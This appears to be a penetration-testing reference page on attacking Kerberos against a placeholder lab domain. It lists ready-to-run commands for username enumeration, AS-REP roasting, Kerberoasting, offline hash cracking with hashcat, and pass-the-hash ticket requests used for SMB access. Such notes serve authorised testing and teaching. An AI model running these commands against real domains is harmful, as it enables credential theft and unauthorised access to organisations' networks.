---
title: "88 - Kerberos"
description: "User discovery, AS-REP roasting, Kerberoasting and key- or ticket-based authentication."
icon: ticket
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  tags:
    visible: false
---

# 88 - Kerberos

<p><i class="fa-ticket" style="color:yellow;">:ticket:</i> <strong>88/TCP &amp; UDP</strong></p>

<details open>

<summary>KDC and user discovery</summary>

{% code title="Identify the KDC" overflow="wrap" %}
```bash
TARGET=192.0.2.10
DOMAIN=lab.example
USER=analyst

nmap -sV -p 88 "$TARGET"
```
{% endcode %}

{% code title="Check candidate usernames" overflow="wrap" %}
```bash
kerbrute userenum --dc "$TARGET" -d "$DOMAIN" users.txt
```
{% endcode %}

</details>

<details open>

<summary>AS-REP roasting</summary>

{% code title="Request AS-REPs without a password" overflow="wrap" %}
```bash
impacket-GetNPUsers "$DOMAIN/" -dc-ip "$TARGET" -usersfile users.txt -no-pass -format hashcat -outputfile asrep.txt
```
{% endcode %}

{% code title="Test an RC4 AS-REP hash offline" overflow="wrap" %}
```bash
hashcat -m 18200 asrep.txt passwords.txt
```
{% endcode %}

Requires preauthentication disabled on the account. Select the cracking mode from the actual returned hash format.

</details>

<details open>

<summary>Kerberoasting</summary>

{% code title="List SPNs with a known account" overflow="wrap" %}
```bash
impacket-GetUserSPNs "$DOMAIN/$USER" -dc-ip "$TARGET"
```
{% endcode %}

{% code title="Request service tickets" overflow="wrap" %}
```bash
impacket-GetUserSPNs "$DOMAIN/$USER" -dc-ip "$TARGET" -request -outputfile tgs.txt
```
{% endcode %}

{% code title="Test an RC4 TGS hash offline" overflow="wrap" %}
```bash
hashcat -m 13100 tgs.txt passwords.txt
```
{% endcode %}

AES tickets need a different cracking mode; RC4 is not guaranteed.

</details>

<details open>

<summary>Keys and existing tickets</summary>

{% code title="Request a TGT with a known NT hash" overflow="wrap" %}
```bash
impacket-getTGT "$DOMAIN/$USER" -hashes ":NT_HASH" -dc-ip "$TARGET"
```
{% endcode %}

{% code title="Use the resulting cache against the service hostname" overflow="wrap" %}
```bash
export KRB5CCNAME="$PWD/analyst.ccache"
impacket-smbclient -k -no-pass "$DOMAIN/$USER@dc01.$DOMAIN"
```
{% endcode %}

Replace NT_HASH and the cache filename. Hostname resolution, service principal and client/KDC time must agree.

</details>
